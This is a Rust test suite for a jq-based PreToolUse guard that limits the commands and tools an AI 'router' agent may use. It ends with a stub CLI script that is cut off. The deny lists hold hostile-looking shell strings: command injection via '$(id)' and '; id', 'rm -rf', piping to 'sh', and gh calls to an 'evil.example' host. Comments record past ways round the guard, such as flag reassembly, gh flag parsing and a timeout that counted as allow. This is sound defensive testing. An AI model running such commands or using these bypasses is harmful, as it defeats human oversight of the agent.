//! The router's enforcement surface (E-ROUTER close review): the PreToolUse guard
//! `scripts/router-guard.jq` as `.claude/settings.json` wires it, the background-session launcher
//! `scripts/router-worker.sh` (with a stub `claude`), the owner-action watch, and the shipped PUSHED watch probe.
//! Needs `jq`, `sh`, `uuidgen` and `shasum` on PATH, as the guard and launcher do.
compiled!();

use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::time::{Duration, Instant};
use tempfile::TempDir;

use crate::common;

fn root() -> &'static Path {
    Path::new(env!("CARGO_MANIFEST_DIR"))
}

/// Run the guard on one PreToolUse input; Some(reason) = denied, None = allowed.
fn guard(agent: &str, tool: &str, input: serde_json::Value) -> Option<String> {
    guard_event(serde_json::json!({"agent_type": agent, "tool_name": tool, "tool_input": input, "cwd": "/r"}))
}

/// Run the guard on one whole PreToolUse event; Some(reason) = denied, None = allowed.
fn guard_event(event: serde_json::Value) -> Option<String> {
    let mut p = Command::new("jq").args(["-c", "-f"]).arg(root().join("scripts/router-guard.jq")).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
    std::io::Write::write_all(&mut p.stdin.take().unwrap(), event.to_string().as_bytes()).unwrap();
    decision(&event, p.wait_with_output().unwrap())
}

/// The guard's verdict on `event` from its process output; Some(reason) = denied, None = allowed.
fn decision(event: &serde_json::Value, o: Output) -> Option<String> {
    assert!(o.status.success(), "guard errored on {event}: {}", String::from_utf8_lossy(&o.stderr));
    let out = String::from_utf8(o.stdout).unwrap();
    if out.trim().is_empty() {
        return None;
    }
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["hookSpecificOutput"]["permissionDecision"], "deny", "{out}");
    Some(v["hookSpecificOutput"]["permissionDecisionReason"].as_str().unwrap().to_string())
}

fn bash(cmd: &str) -> Option<String> {
    guard("router", "Bash", serde_json::json!({ "command": cmd }))
}

fn settings() -> serde_json::Value {
    serde_json::from_str(&std::fs::read_to_string(root().join(".claude/settings.json")).unwrap()).unwrap()
}

/// Blocker 1 of the close review: `--out""put=` (and kin) reached the shell as `--output=` because the
/// hook judged raw shell text by substring. Every documented shape still passes.
#[test]
fn router_bash_guard_judges_plain_words_so_shell_cannot_reassemble_a_denied_flag() {
    for denied in [
        r#"git log -1 --format=#!/bin/sh%n --out""put=scripts/router-worker.sh"#,
        "git log -1 --out''put=x",
        r"git log -1 --out\put=x",
        "git log -1 --out{put,}=x",
        "git log -1 --outp=x",
        "git show --output=x HEAD",
        "git log $(id)",
        "git log `id`",
        "git status; rm -rf x",
        "git log | sh",
        "git log > x",
        "git log\nrm x",
        "git log -- *.rs",
        "gh pr list -R evil.example/a/b",
        "gh pr list --repo=evil.example/a/b",
        // fix-round re-check: a -R inside a short-flag cluster, a PR URL, gh's jq over the environment
        "gh pr list -dR evil.example/a/b",
        "gh pr view -cRevil.example/a/b 1",
        "gh pr view https://evil.example/o/SECRET/pull/1",
        "gh pr list --json number -q env",
        "gh pr view 1 --web",
        "scripts/router-worker.sh spawn a ../x .router/briefs/a.md opus",
        "scripts/router-worker.sh wait ../x",
        "scripts/router-worker.sh wait n;id",
        "scripts/router-worker.sh wait $(id)",
        "rm -rf x",
        "claude -p hi",
        "kill 1",
        "git -c core.pager=sh log",
        "scripts/router-watch.sh pushed 1a2b3c4 main --upload-pack=x",
        "scripts/router-watch.sh commit -b x y",
        "scripts/router-watch.sh commit b 1a2b3c4 ../x",
        "X=1 scripts/router-watch.sh signed 1a2b3c4",
        "scripts/router-watch.sh watch main",
        "scripts/router-watch.sh signed",
        "scripts/router-watch.sh signed $(id)",
        // the watch word class: plain words only, never a dots-only path, a rev expression or a flag
        "scripts/router-watch.sh merged 1a2b3c4 main+x",
        "scripts/router-watch.sh commit a:b 1a2b3c4",
        "scripts/router-watch.sh signed HEAD^",
        "scripts/router-watch.sh signed HEAD~1",
        "scripts/router-watch.sh merged 1a2b3c4 main@{1}",
        r#"scripts/router-watch.sh signed "1a2b3c4""#,
        "scripts/router-watch.sh signed '1a2b3c4'",
        r"scripts/router-watch.sh signed 1a2b\3c4",
        "scripts/router-watch.sh signed  1a2b3c4",
        "scripts/router-watch.sh commit b 1a2b3c4 .",
        "scripts/router-watch.sh commit b 1a2b3c4 ..",
        "scripts/router-watch.sh commit b 1a2b3c4 ...",
        "scripts/router-watch.sh pushed 1a2b3c4 a--output",
        "scripts/router-watch.sh signed x=y",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    // DoS: an unbounded trim once ran past the hook's 10s timeout, which Claude Code treats as allow
    let t = Instant::now();
    assert!(bash(&format!("rm -rf x{}y", " ".repeat(100_000))).is_some());
    assert!(t.elapsed() < Duration::from_secs(3), "guard took {:?} on a long command", t.elapsed());
    assert!(bash("rm x").unwrap().contains("scripts/router-watch.sh commit|signed|merged|pushed|tagged"), "deny message omits the watch shape");
    assert!(bash("rm x").unwrap().contains("scripts/router-inbox.sh"), "deny message omits the inbox shape");
    assert!(bash("rm x").unwrap().contains("scripts/router-app.sh"), "deny message omits the update log's shapes");

    let mut allowed = vec![
        "git log --oneline -5".to_string(),
        "git diff HEAD~1 HEAD^ -- src/main.rs".into(),
        "git log -1 --notes=mr --format=%N 9787799dccec525966570861689ccb6e2c2fc615".into(),
        "git show HEAD:src/main.rs".into(),
        "gh pr view 12 --json title,state".into(),
        "gh pr list --state open -L 5 --author vuluu".into(),
        "gh pr status".into(),
        "scripts/router-worker.sh spawn e-x-w1 /Users/o/Keel-x .router/briefs/e-x-w1.md opus".into(),
        "scripts/router-worker.sh worktree add wu/E-X/w1-a".into(),
        "scripts/router-worker.sh stop e-x-w1".into(),
        "scripts/router-watch.sh commit wu/E-SEED2/w12-owner-watch fa5a25d16d953d5858c35b58e6025a6a7903ff8b skills/keel-router/SKILL.md .claude/skills/keel-router/SKILL.md".into(),
        "scripts/router-watch.sh signed fa5a25d16d953d5858c35b58e6025a6a7903ff8b".into(),
        "scripts/router-watch.sh merged fa5a25d epic/E-SEED2".into(),
        "scripts/router-watch.sh pushed fa5a25d main".into(),
        "scripts/router-watch.sh tagged v0.2.0 fa5a25d".into(),
        "scripts/router-watch.sh commit b fa5a25d .claude/x .a.b/c".into(),
    ];
    // permissions.allow serves workers and the router alike: every router entry is a shape the guard
    // accepts (one source of truth, no drift); every worker-only entry is one it refuses the router.
    // the launcher and `router-watch.sh` (E-SEED2.W12) are router entries; cargo/keel are
    // worker-only, and these shapes stay refused whether or not settings lists them.
    let mut worker_only: Vec<String> =
        ["cargo test", "cargo build", "keel notes write test", "keel preflight wu HEAD", "keel check"].map(String::from).to_vec();
    for a in settings()["permissions"]["allow"].as_array().unwrap() {
        let a = a.as_str().unwrap().strip_prefix("Bash(").unwrap().strip_suffix(')').unwrap();
        let cmd = match a.strip_suffix(" *") {
            Some(p) if p.ends_with(" stop") || p.ends_with(" resume") || p.ends_with(" status") || p.ends_with(" watchdog start") => format!("{p} n"),
            Some(p) if p.ends_with(" worktree add") || p.ends_with(" worktree remove") => format!("{p} wu/E-X/w1-a"),
            Some(p) if p.ends_with("router-watch.sh") => format!("{p} signed 1a2b3c4"),
            // E-WSANDBOX.W7 G1: one line per kind
            Some(p) if p.contains("router-watch.sh ") => format!("{p} 1a2b3c4"),
            Some(p) if p.ends_with("router-inbox.sh watch") => format!("{p} 6600"),
            Some(p) if p.ends_with("router-inbox.sh consume") => format!("{p} 1794659383-abc123"),
            Some(p) if p.ends_with("router-app.sh start") => format!("{p} keel-1c"),
            Some(p) if p.ends_with("router-app.sh stage") => format!("{p} E-APPLIST.W1 plan-to-read 1a2b3c4"),
            Some(p) if p.ends_with("router-app.sh del") => format!("{p} question/q1"),
            Some(p) if p.starts_with("scripts/") => format!("{p} n /w .router/briefs/n.md opus"),
            Some(p) => format!("{p} HEAD"),
            None => a.to_string(),
        };
        if ["cargo ", "keel "].iter().any(|w| a.starts_with(w)) {
            worker_only.push(cmd);
        } else {
            allowed.push(cmd);
        }
    }
    for ok in &allowed {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
    for w in &worker_only {
        assert!(bash(w).is_some(), "guard allowed worker-only {w:?} to the router");
    }
}

/// E-RGUARD.W2: the router may run the owner sender as one plain shape per mode, and write the
/// body file it reads; a quoted body or any other notify path is not a shape the guard allows.
#[test]
fn router_guard_allows_the_owner_sender_only_as_a_plain_shape() {
    for ok in ["scripts/notify-owner.py --check", "scripts/notify-owner.py --send", "scripts/notify-owner.py --dry-run"] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for bad in [
        "scripts/notify-owner.py --send hello",
        "scripts/notify-owner.py --send 'hello; rm -rf x'",
        "scripts/notify-owner.py --check extra",
        "scripts/notify-owner.py",
    ] {
        assert!(bash(bad).is_some(), "guard allowed {bad:?}");
    }
    let write = |p: &str| guard("router", "Write", serde_json::json!({ "file_path": p }));
    assert_eq!(write("/r/.router/notify/owner.md"), None, "the owner body must be writable");
    assert!(write("/r/.router/notify/other.md").is_some(), "only owner.md is the notify body");
    assert!(write("/r/.router/briefs/x.txt").is_some(), "a brief is a .md file");
}

/// E-RGUARD epic review round 1: the owner body's path is held twice, as the sender's
/// `DEFAULT_BODY` and as the guard's Write rule. Both are read from their files here: the guard
/// admits a router Write to exactly the path the sender reads from its working directory. The
/// import runs with bytecode off (`-B`, PYTHONDONTWRITEBYTECODE), so no `scripts/__pycache__`
/// lands in the checkout.
#[test]
fn the_guard_admits_the_body_path_the_owner_sender_reads() {
    let load = "import importlib.util, sys\n\
                spec = importlib.util.spec_from_file_location('notify_owner', sys.argv[1])\n\
                module = importlib.util.module_from_spec(spec)\n\
                spec.loader.exec_module(module)\n\
                print(module.DEFAULT_BODY.as_posix())";
    let cache = root().join("scripts/__pycache__");
    let cached_before = cache.exists();
    let o =
        common::cmd("python3").arg("-B").env("PYTHONDONTWRITEBYTECODE", "1").arg("-c").arg(load).arg(root().join("scripts/notify-owner.py")).output().unwrap();
    assert!(cached_before || !cache.exists(), "reading DEFAULT_BODY wrote {} into the checkout", cache.display());
    assert!(o.status.success(), "could not read DEFAULT_BODY: {}", String::from_utf8_lossy(&o.stderr));
    let body = String::from_utf8(o.stdout).unwrap().trim().to_string();
    assert!(!body.is_empty() && !body.starts_with('/'), "the sender's body is not a checkout-relative path: {body:?}");
    let write = |p: &str| guard("router", "Write", serde_json::json!({ "file_path": format!("/r/{p}") }));
    assert_eq!(write(&body), None, "the guard refuses the router's Write to the body the sender reads: {body}");
    assert!(write(&format!("{body}.bak")).is_some(), "the guard admits a path beside the sender's body");
}

/// Review of 67b0de5: the guard must split gh's argv the way gh's flag parser (pflag) does. A
/// single-dash long name is a short flag plus an attached value to gh (`-label` = `-l abel`), so
/// the "value" after it becomes a flag of its own (`-label -R evil` really contacted evil.invalid);
/// a value starting with `-` is the same hole from the other side. Lists every leak, not the first.
#[test]
fn router_bash_guard_reads_gh_flags_as_gh_does() {
    let denied = [
        "gh pr list -label -R evil.example/a/b",
        "gh pr list -limit -R x/a/b",
        "gh pr list -author -R x/a/b",
        "gh pr list -label -q env --json number",
        "gh pr list -l -R x/a/b",
        "gh pr list -label --repo x/a/b",
        "gh pr list -author -w",
        // -s is --state to gh: only its enum check stops these today
        "gh pr list -state -R x/a/b",
        "gh pr list -search -R x/a/b",
        // gh has no -b/-h short today; one added later would make these live
        "gh pr list -base -R x/a/b",
        "gh pr list -head -R x/a/b",
        "gh pr view 1 -json -R x/a/b",
        // a value that is itself flag-shaped, and a short letter spelled as a long name
        "gh pr list --label -q env",
        "gh pr list --json=-R x/a/b",
        "gh pr list -L=-R x/a/b",
        "gh pr list --L 5",
    ];
    let leaks: Vec<_> = denied.iter().filter(|c| bash(c).is_none()).collect();
    assert!(leaks.is_empty(), "guard allowed {leaks:#?}");

    for ok in [
        "gh pr view 12 --json title,state",
        "gh pr list --state open -L 5 --author vuluu",
        "gh pr list -L=5 -s=open",
        "gh pr status",
        "gh pr status --json=a,b",
        "gh pr list -l bug -A vuluu -B main -H wu/x -S fix --label x --limit 3 --base main --head x --search y",
    ] {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
}

/// Blocker 2 of the close review: `Agent`-tool subagents report their own agent_type, so the router
/// guard never sees them; the router may not start one, nor use any tool its agent file omits.
#[test]
fn router_guard_confines_the_router_to_its_tools_and_leaves_other_agents_alone() {
    for t in ["Agent", "Task", "Edit", "MultiEdit", "NotebookEdit", "Monitor", "mcp__x__y"] {
        assert!(guard("router", t, serde_json::json!({})).is_some(), "router may use {t}");
    }
    assert!(guard("router", "Skill", serde_json::json!({"skill": "code-review"})).is_some());
    assert_eq!(guard("router", "Skill", serde_json::json!({"skill": "keel-router"})), None);
    assert_eq!(guard("router", "Read", serde_json::json!({"file_path": "/etc/hosts"})), None);
    assert_eq!(guard("router", "Write", serde_json::json!({"file_path": "/r/.router/briefs/w1.md"})), None);
    for p in ["/r/.router/briefs/../x.md", "/r/scripts/router-worker.sh", "/r/.router/briefs/sub/x.md", "/r/.router/briefs/.x.md"] {
        assert!(guard("router", "Write", serde_json::json!({ "file_path": p })).is_some(), "router may Write {p}");
    }
    for a in ["worker", "general-purpose"] {
        assert_eq!(guard(a, "Bash", serde_json::json!({"command": "rm -rf x; claude -p hi"})), None);
        assert_eq!(guard(a, "Agent", serde_json::json!({})), None);
    }

    // the guard's tool list is exactly router.md's tools: line
    let agent = std::fs::read_to_string(root().join(".claude/agents/router.md")).unwrap();
    let mut md: Vec<&str> = agent.lines().find_map(|l| l.strip_prefix("tools:")).unwrap().split(',').map(str::trim).collect();
    let jq = std::fs::read_to_string(root().join("scripts/router-guard.jq")).unwrap();
    let def = jq.lines().find_map(|l| l.strip_prefix("def tools: [")).unwrap();
    let mut g: Vec<&str> = def.split(']').next().unwrap().split(',').map(|s| s.trim().trim_matches('"')).collect();
    md.sort();
    g.sort();
    assert_eq!(md, g, "router.md tools: and the guard's tools differ");
    assert!(!md.contains(&"Agent"), "router.md grants Agent");
}

/// Router SendMessage PreToolUse events as Claude Code 2.1.288 delivered them (E-ROUTER3.W1 capture;
/// ids and paths replaced). The harness adds type, recipient and content to what the router wrote,
/// which the old closed key set denied (backlog e-router-v2 R8).
const CAPTURED_SEND_MESSAGE: [&str; 2] = [
    r#"{"session_id":"s","transcript_path":"/t.jsonl","cwd":"/r","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"default","agent_type":"router","hook_event_name":"PreToolUse","tool_name":"SendMessage","tool_input":{"to":"e-x-w1","message":"","notify_when_idle":true,"type":"message","recipient":"e-x-w1","content":""},"tool_use_id":"u1"}"#,
    r#"{"session_id":"s","transcript_path":"/t.jsonl","cwd":"/r","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"default","agent_type":"router","hook_event_name":"PreToolUse","tool_name":"SendMessage","tool_input":{"to":"e-x-w1","summary":"ping","message":"ping: reply with pong","type":"message","recipient":"e-x-w1","content":"ping: reply with pong"},"tool_use_id":"u2"}"#,
];

/// E-ROUTER3.W1 (DEC-42): the router may message any named worker, an idle subscription or content
/// that steers it; the guard judges only the addressee, so harness-added keys never deny a call.
#[test]
fn router_guard_allows_send_message_to_a_named_worker_as_the_harness_sends_it() {
    for e in CAPTURED_SEND_MESSAGE {
        assert_eq!(guard_event(serde_json::from_str(e).unwrap()), None, "guard denied the captured {e}");
    }
    let send = |i: serde_json::Value| guard("router", "SendMessage", i);
    for ok in [
        serde_json::json!({"to": "e-x-w1", "notify_when_idle": true}),
        serde_json::json!({"to": "e-x-w1 [3fa9c1]", "message": "answer: keep the old flag", "summary": "answer"}),
        serde_json::json!({"to": "e-x-w1", "message": {"type": "shutdown_request"}}),
    ] {
        assert_eq!(send(ok.clone()), None, "guard denied {ok}");
    }
    for denied in [
        serde_json::json!({"message": "hi"}),
        serde_json::json!({"to": "", "message": "hi"}),
        serde_json::json!({"to": ["e-x-w1"], "message": "hi"}),
        serde_json::json!({"to": null, "notify_when_idle": true}),
        serde_json::json!("e-x-w1"),
        serde_json::json!(null),
    ] {
        assert!(send(denied.clone()).unwrap().contains("non-empty string"), "guard allowed {denied}");
    }
    assert_eq!(guard("router", "ListAgents", serde_json::json!({})), None);
    assert_eq!(guard("worker", "SendMessage", serde_json::json!({})), None);
}

/// E-RGUARD.W3: the router arms the report channel and acks with it; it never posts. The body is
/// free text, so `post` is the one verb no plain-word guard can admit.
#[test]
fn router_guard_admits_the_inbox_watcher_and_consume_but_never_post() {
    for ok in [
        "scripts/router-inbox.sh init",
        "scripts/router-inbox.sh status",
        "scripts/router-inbox.sh watch 6600",
        "scripts/router-inbox.sh watch 0",
        "scripts/router-inbox.sh consume 1794659383-abc123",
        "scripts/router-inbox.sh consume 1a.b_c-D",
    ] {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
    let settings = settings();
    let allow: Vec<&str> = settings["permissions"]["allow"].as_array().unwrap().iter().map(|v| v.as_str().unwrap()).collect();
    assert!(!allow.contains(&"Bash(scripts/router-inbox.sh *)"), "settings still admit every inbox verb: {allow:?}");
    assert!(
        allow.contains(&"Bash(scripts/router-inbox.sh watch *)") && allow.contains(&"Bash(scripts/router-inbox.sh consume *)"),
        "the router's two shapes are not allowlisted: {allow:?}"
    );
    for denied in [
        "scripts/router-inbox.sh",
        "scripts/router-inbox.sh post",
        "scripts/router-inbox.sh post e-rguard-w3 REPORT hi",
        "scripts/router-inbox.sh watch",
        "scripts/router-inbox.sh watch -1",
        "scripts/router-inbox.sh watch 1x",
        "scripts/router-inbox.sh watch 6600 extra",
        "scripts/router-inbox.sh consume",
        "scripts/router-inbox.sh consume ../x",
        "scripts/router-inbox.sh consume x/y",
        "scripts/router-inbox.sh consume 1794659383-abc extra",
        "scripts/router-inbox.sh init extra",
        "scripts/router-inbox.sh status extra",
        "scripts/router-inbox.sh rm x",
        "scripts/router-inbox.sh watch 6600; id",
        r#"scripts/router-inbox.sh watch "6600""#,
        "X=1 scripts/router-inbox.sh watch 6600",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
}

/// E-APPLIST.W1 (K14): the router writes its update log in plain words only - start with its name, a
/// work unit's stage, and the del of a question or a stage. `set` and `alert` carry free JSON, which no
/// plain-word guard can admit (the inbox's post precedent): they are for programs called without a shell.
#[test]
fn router_guard_admits_the_update_log_in_plain_words_only() {
    for ok in [
        "scripts/router-app.sh start keel-1c",
        "scripts/router-app.sh start a",
        "scripts/router-app.sh stage E-APPLIST.W1 plan-in-work",
        "scripts/router-app.sh stage E-APPLIST.W1 plan-to-read 1a2b3c4",
        "scripts/router-app.sh stage E-X.W12 plan-approved",
        "scripts/router-app.sh stage E-X.W1 building fa5a25d16d953d5858c35b58e6025a6a7903ff8b",
        "scripts/router-app.sh stage E-X.W1 in-review",
        "scripts/router-app.sh del question/q-1",
        "scripts/router-app.sh del wu/E-X.W1/stage",
    ] {
        assert_eq!(bash(ok), None, "guard denied documented shape {ok:?}");
    }
    for denied in [
        "scripts/router-app.sh",
        "scripts/router-app.sh start",
        "scripts/router-app.sh start keel-1c extra",
        "scripts/router-app.sh set worker/w1 1",
        "scripts/router-app.sh set router keel-1c",
        r#"scripts/router-app.sh set question/q1 "x""#,
        r#"scripts/router-app.sh alert {"headline":"h"}"#,
        "scripts/router-app.sh alert x",
        "scripts/router-app.sh del router",
        "scripts/router-app.sh del facts",
        "scripts/router-app.sh del worker/w1",
        "scripts/router-app.sh del worker/w1/report",
        "scripts/router-app.sh del epic/E-X/paused",
        "scripts/router-app.sh del wu/E-X.W1/conflict",
        "scripts/router-app.sh del question/q1 extra",
        "scripts/router-app.sh stage E-X.W1",
        "scripts/router-app.sh stage E-X.W1 done",
        "scripts/router-app.sh stage E-X.W1 building 1a2b3c4 extra",
        "scripts/router-app.sh stage E-X.W1 building HEAD",
        "scripts/router-app.sh stage E-X.W1 building HEAD~1",
        "scripts/router-app.sh start 'keel-1c'",
        r#"scripts/router-app.sh start "keel-1c""#,
        "scripts/router-app.sh start $USER",
        "scripts/router-app.sh start keel-1c > x",
        "scripts/router-app.sh start keel-1c; id",
        "scripts/router-app.sh start keel-1c && id",
        "X=1 scripts/router-app.sh start keel-1c",
        "scripts/../scripts/router-app.sh start keel-1c",
        "scripts/router-app.sh del question/../x",
        "scripts/router-app.sh wipe",
        "sh scripts/router-app.sh start keel-1c",
        "./scripts/router-app.sh start keel-1c",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    assert!(
        bash("scripts/router-app.sh set worker/w1 1")
            .unwrap()
            .contains("router-app.sh start <name>|stage <wu> <stage> [<tip>]|del question/<id>|del wu/<wu>/stage"),
        "the deny message does not name the update log's shapes"
    );
}

/// E-APPLIST.W1: the guard and `scripts/router-app.sh` each hold the router's words, so every probe of
/// the router's three shapes gets the same verdict from both, as the inbox pair does: the router is
/// never denied a word the script takes, and never admitted to one the script refuses.
#[test]
fn the_guard_and_the_app_script_take_the_same_words() {
    let d = TempDir::new().unwrap();
    let main = d.path().join("main");
    std::fs::create_dir_all(main.join("scripts")).unwrap();
    std::fs::copy(root().join("scripts/router-app.sh"), main.join("scripts/router-app.sh")).unwrap();
    common::git_shim(&d.path().join("shim"));
    let path = common::path_with(d.path().join("shim"));
    assert!(common::cmd("git").args(["init", "-q"]).current_dir(&main).output().unwrap().status.success());
    let script = |words: &str| {
        let o = common::cmd("sh").arg(main.join("scripts/router-app.sh")).args(words.split(' ')).env("PATH", &path).output().unwrap();
        let out = format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr));
        match o.status.code() {
            Some(0) => true,
            Some(2) => false,
            c => panic!("{words:?}: exit {c:?}: {out}"),
        }
    };
    assert!(script("start keel-1c"), "the script refuses its own start");
    let long = |n: usize| "a".repeat(n);
    let mut probes: Vec<String> = Vec::new();
    for name in ["keel-1c", "a", "0", "a-", "-a", "A", "a_b", "a.b", "a:b", &long(32), &long(33)] {
        probes.push(format!("start {name}"));
    }
    for wu in [
        "E-X.W1",
        "E-APPLIST.W1",
        "E-A1B2.W999",
        "E-X.W1000",
        "E-x.W1",
        "E-.W1",
        "E-X.W",
        "E-X.w1",
        "X-X.W1",
        &format!("E-{}.W1", "A".repeat(16)),
        &format!("E-{}.W1", "A".repeat(17)),
    ] {
        probes.push(format!("stage {wu} building"));
        probes.push(format!("del wu/{wu}/stage"));
    }
    for stage in ["plan-in-work", "plan-to-read", "plan-approved", "building", "in-review", "plan", "done", "Building", "in_review"] {
        probes.push(format!("stage E-X.W1 {stage}"));
    }
    for tip in ["1a2b3c4", "1a2b3c", &"f".repeat(40), &"f".repeat(41), "1A2B3C4", "1a2b3cg", "HEAD"] {
        probes.push(format!("stage E-X.W1 building {tip}"));
    }
    for id in ["q1", "q-1", "0", "-q", "Q1", "q_1", "q.1", "q:1", &long(41), &long(42)] {
        probes.push(format!("del question/{id}"));
    }
    for p in &probes {
        let by_guard = bash(&format!("scripts/router-app.sh {p}")).is_none();
        let by_script = script(p);
        assert_eq!(by_guard, by_script, "{p:?}: guard admits {by_guard}, script takes {by_script}");
    }
}

/// E-APPLIST.W1: the settings allow exactly the three update-log verbs the guard admits, never the
/// whole script: `set` and `alert` stay a prompt and a guard denial.
#[test]
fn settings_allow_exactly_the_app_shapes_the_guard_admits() {
    let mut verbs: Vec<String> = settings()["permissions"]["allow"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|a| a.as_str().unwrap().strip_prefix("Bash(scripts/router-app.sh").map(String::from))
        .collect();
    verbs.sort();
    assert_eq!(verbs, [" del *)", " stage *)", " start *)"], "the settings' update-log entries");
    for (v, arg) in [("start", "keel-1c"), ("stage", "E-X.W1 building"), ("del", "question/q1")] {
        assert_eq!(bash(&format!("scripts/router-app.sh {v} {arg}")), None, "the guard refuses the allowed {v}");
    }
    for v in ["set worker/w1 1", "alert x"] {
        assert!(bash(&format!("scripts/router-app.sh {v}")).is_some(), "the guard admits {v}");
    }
}

/// Review round 2, I10: the guard and `scripts/router-inbox.sh` each hold the consume-id and the
/// watch-seconds grammar, so every probe here must get the same verdict from both: the router is
/// never denied an id the script takes, and never admitted to one the script refuses.
#[test]
fn the_guard_and_the_inbox_script_take_the_same_ids_and_seconds() {
    let d = TempDir::new().unwrap();
    let inbox = d.path().join("inbox");
    std::fs::create_dir_all(inbox.join("read")).unwrap();
    let script = |args: &[&str], dir: &Path| {
        let o = common::cmd("sh").arg(root().join("scripts/router-inbox.sh")).args(args).env("ROUTER_INBOX_DIR", dir).output().unwrap();
        String::from_utf8_lossy(&o.stderr).into_owned()
    };
    let long = "a".repeat(300);
    for id in ["1794659383-abc123", "a", "A9", "1a.b_c-D", "x.msg", "_x", ".x", "-x", "a..b", "a/b", "a+b", "a:b", "a=b", "a@b", "a~b", &long] {
        let err = script(&["consume", id], &inbox);
        let by_script = err.contains("MISSING");
        assert!(by_script || err.contains("bad id"), "consume {id:?}: {err}");
        let by_guard = bash(&format!("scripts/router-inbox.sh consume {id}")).is_none();
        assert_eq!(by_guard, by_script, "consume {id:?}: guard admits {by_guard}, script takes {by_script} ({err})");
    }
    let none = d.path().join("no-inbox");
    for n in ["0", "1", "6600", "9999999", "01", "0000000", "12345678", "1x", "-1", "+1", "1.5"] {
        let err = script(&["watch", n], &none);
        let by_script = err.contains("NO-INBOX");
        assert!(by_script || err.contains("max must be"), "watch {n:?}: {err}");
        let by_guard = bash(&format!("scripts/router-inbox.sh watch {n}")).is_none();
        assert_eq!(by_guard, by_script, "watch {n:?}: guard admits {by_guard}, script takes {by_script} ({err})");
    }
}

/// Important of the close review: a hook that errors (no jq, no guard file) must deny, not allow.
#[test]
fn settings_run_the_guard_on_every_tool_and_fail_closed() {
    let pre = settings()["hooks"]["PreToolUse"].as_array().unwrap().clone();
    assert_eq!(pre.len(), 1, "one PreToolUse group: the guard");
    assert!(pre[0].get("matcher").is_none(), "the guard must see every tool");
    let cmd = pre[0]["hooks"][0]["command"].as_str().unwrap().to_string();
    let run = |dir: &Path, path: &str| {
        let mut p = common::cmd("/bin/sh")
            .args(["-c", &cmd])
            .env("CLAUDE_PROJECT_DIR", dir)
            .env("PATH", path)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let ev = r#"{"agent_type":"router","tool_name":"Agent","tool_input":{}}"#;
        std::io::Write::write_all(&mut p.stdin.take().unwrap(), ev.as_bytes()).unwrap();
        p.wait_with_output().unwrap()
    };
    let path = common::path().to_string();
    let o = run(root(), &path);
    assert!(o.status.success() && String::from_utf8_lossy(&o.stdout).contains("\"deny\""), "{o:?}");
    let empty = TempDir::new().unwrap();
    assert_eq!(run(empty.path(), &path).status.code(), Some(2), "missing guard file must block");
    assert_eq!(run(root(), empty.path().to_str().unwrap()).status.code(), Some(2), "missing jq must block");
}

/// Upper bound on any wait for another process; a hung script fails the test instead of hanging it.
const BOUND: Duration = Duration::from_secs(10);
/// The bound a test passes when it expects the wait to fail: "never" holds at any length.
const NEVER: Duration = Duration::from_millis(100);

fn git(d: &Path, a: &[&str]) -> Output {
    let o = common::as_tester(common::cmd("git").args(["-c", "core.hooksPath=/dev/null"]).args(a).current_dir(d)).output().unwrap();
    assert!(o.status.success(), "git {a:?}: {}", String::from_utf8_lossy(&o.stderr));
    o
}

struct Launcher {
    _d: TempDir,
    main: PathBuf,
    wt: PathBuf,
    wt2: PathBuf,
    stub: PathBuf,
    state: PathBuf,
}

/// The stub `claude` the launcher runs through $ROUTER_CLAUDE, playing Claude Code 2.1.288's
/// background CLI as the E-ROUTER3.W10 probes saw it. Every call appends its working directory and
/// its argv (each argument bracketed, so boundaries are visible) to $STUB_STATE/calls and exits at
/// once; the GIT_* variables each call sees are appended to $STUB_STATE/git-env. `--bg` lists a new
/// idle background session in $STUB_STATE/sessions.json (named by `-n`) and prints the `backgrounded` line; while
/// $STUB_STATE/refuse exists it prints that file and exits 1, and while $STUB_STATE/unlisted exists it
/// starts nothing it lists. `agents --json` prints the list; while $STUB_STATE/agents-ok holds k it
/// succeeds k more times, then fails printing to stderr only. After printing: while $STUB_STATE/vanish
/// exists it empties the list (a session that ends between two looks), while $STUB_STATE/swap exists a
/// busy session is replaced by an idle one of the same name under a new id, and while
/// $STUB_STATE/settle exists every session turns idle (a turn that ends between two looks), and while
/// $STUB_STATE/after-agents exists it runs that script once and removes it (a session that starts and
/// seals its run dir right after a list was read; E-WSANDBOX.W7 review round 1). `stop <id>`
/// delists the id, `rm` only records. The pnpm variables a session sees are appended to
/// $STUB_STATE/pnpm-env from its `--settings` env object only, never from the stub's own process env:
/// `claude --bg` hands the session to the Claude Code daemon, which does not pass the caller's
/// environment on (E-WSANDBOX.W10, the e2e of 2026-11-28).
fn stub_claude(stub: &Path) {
    std::fs::write(stub, concat!(
        "#!/bin/sh\nS=$STUB_STATE\nprintf '%s ' \"$PWD\" >> \"$S/calls\"; printf '[%s]' \"$@\" >> \"$S/calls\"; echo >> \"$S/calls\"\n",
        "env | grep '^GIT_' >> \"$S/git-env\"\n",
        "st= p=; for a in \"$@\"; do [ \"$p\" != --settings ] || st=$a; p=$a; done\n",
        "[ -z \"$st\" ] || printf '%s' \"$st\" | jq -r '.env // {} | to_entries[] | select(.key | test(\"^(PNPM_HOME|pnpm_config_)\")) | \"\\(.key)=\\(.value)\"' >> \"$S/pnpm-env\"\n",
        "[ -s \"$S/sessions.json\" ] || echo '[]' > \"$S/sessions.json\"\n",
        "case \"$1\" in\n",
        "  agents) if [ -e \"$S/agents-ok\" ]; then k=$(cat \"$S/agents-ok\"); [ \"$k\" -gt 0 ] || { echo 'Error: no supervisor' >&2; exit 1; }; echo $((k - 1)) > \"$S/agents-ok\"; fi\n",
